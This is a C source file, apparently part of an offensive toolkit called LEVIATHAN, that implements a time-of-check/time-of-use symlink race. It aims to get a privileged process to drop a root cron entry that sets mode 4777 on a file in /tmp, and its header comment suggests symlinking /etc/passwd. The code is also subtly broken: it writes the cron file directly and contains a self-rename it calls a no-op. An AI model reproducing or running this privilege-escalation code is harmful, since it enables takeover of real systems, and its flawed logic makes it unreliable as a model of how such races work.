/*
 * LEVIATHAN — TOCTOU (TIME-OF-CHECK / TIME-OF-USE) RACE
 * Two threads race between a privileged process's existence check
 * (access / stat) and its use (open / write). We swap a benign file
 * for a privileged target symlink during the gap.
 *
 * Use case: e.g. ln -s /etc/passwd /tmp/benign — and let a
 * privileged cron script write to /tmp/benign in the race window.
 */

#include "../include/advanced.h"

#ifdef __linux__

#include <fcntl.h>
#include <unistd.h>
#include <sys/stat.h>
#include <string.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>

#define LV_TOCTOU_TARGET  "/etc/cron.d/lv_payload"
#define LV_TOCTOU_BENIGN  "/tmp/lv_benign_file"
#define LV_TOCTOU_LINK    "/tmp/lv_proxy_link"
#define LV_TOCTOU_ROUNDS  20000

static volatile int g_toctou_run;

static void *toctou_jitter(void *arg) {
    (void)arg;
    while (g_toctou_run) {
        /* Swap : create benign file, then replace it with symlink to target. */
        int f = open(LV_TOCTOU_BENIGN, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (f >= 0) {
            write(f, "noop", 4);
            close(f);
        }
        unlink(LV_TOCTOU_LINK);
        symlink(LV_TOCTOU_TARGET, LV_TOCTOU_LINK);

        unlink(LV_TOCTOU_BENIGN);

        /* Victim race: open LV_TOCTOU_BENIGN thinking they get a regular file,
         * but we may have swapped it. Variation: rename benign -> link target. */
        rename(LV_TOCTOU_BENIGN, LV_TOCTOU_BENIGN);   /* no-op for ordering */
    }
    return NULL;
}

static void toctou_exploit_once(void) {
    /* Drop the payload we want the privileged process to install. */
    const char *payload = "* * * * * root chmod 4777 /tmp/lv_elevate\n";
    int p = open(LV_TOCTOU_TARGET, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (p >= 0) {
        write(p, payload, strlen(payload));
        close(p);
    }

    /* Create the benign file that the privileged tool will be tricked into reading. */
    int f = open(LV_TOCTOU_BENIGN, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (f >= 0) { write(f, "benign", 6); close(f); }
}

void ad_toctou(void) {
    g_toctou_run = 1;
    pthread_t t;
    pthread_create(&t, NULL, toctou_jitter, NULL);

    for (u32 i = 0; i < LV_TOCTOU_ROUNDS; i++) {
        toctou_exploit_once();
    }

    g_toctou_run = 0;
    pthread_join(t, NULL);

    unlink(LV_TOCTOU_BENIGN);
    unlink(LV_TOCTOU_LINK);
}

#else

void ad_toctou(void) {
}

#endif
